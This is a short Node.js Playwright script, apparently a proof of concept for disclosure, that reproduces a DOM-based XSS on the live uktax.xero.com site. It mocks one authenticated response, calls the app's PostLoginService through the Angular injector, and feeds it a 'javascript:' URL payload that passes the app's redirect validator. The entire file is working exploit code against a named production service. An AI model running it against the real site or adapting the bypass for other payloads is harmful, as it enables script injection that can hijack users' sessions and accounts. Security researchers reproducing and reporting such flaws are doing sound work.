// Reproduce the uktax.xero.com returnUrl DOM-XSS WITHOUT a Tax-UK account.
// Mocks ONLY the one authed response (GetUserOnboardStatusContextSecure -> onboardStatus:5),
// then invokes the app's OWN PostLoginService.validateLoginInWithRedirect(payload).
// Run:  npm i playwright && npx playwright install chromium && node repro-mock.mjs
import { chromium } from 'playwright';
const PAYLOAD = "javascript:alert('XSS on '+document.domain)//viewfiling/x/1";
const b = await chromium.launch({ headless:true });
const p = await b.newPage();
let fired = null;
p.on('dialog', async d => { fired = d.message(); console.log('ALERT FIRED:', d.message()); await d.accept(); });
await p.route('**/Account/GetUserOnboardStatusContextSecure*', r =>
  r.fulfill({ status:200, contentType:'application/json', body: JSON.stringify({onboardStatus:5, OnboardStatus:5, status:5}) }));
await p.goto('https://uktax.xero.com/#!/', { waitUntil:'load' });
await p.waitForFunction(() => !!window.angular, { timeout:20000 });
await p.waitForTimeout(2500);
await p.evaluate(async (payload) => {
  const getInj = () => { for (const el of [document.documentElement, document.body, document.querySelector('.ng-scope'), document]) { try { const i = el && angular.element(el).injector(); if (i) return i; } catch(e){} } };
  const inj = getInj();
  const vs = inj.get('HomeNavigationService');
  console.log('app validator accepts payload:', vs && vs.urlIsValidRedirectUrl && vs.urlIsValidRedirectUrl(payload));
  inj.get('PostLoginService').validateLoginInWithRedirect(payload); // -> $window.location.href = payload
}, PAYLOAD);
await p.waitForTimeout(5000);
console.log(fired ? 'RESULT: XSS confirmed in uktax.xero.com origin' : 'RESULT: no dialog');
await b.close();
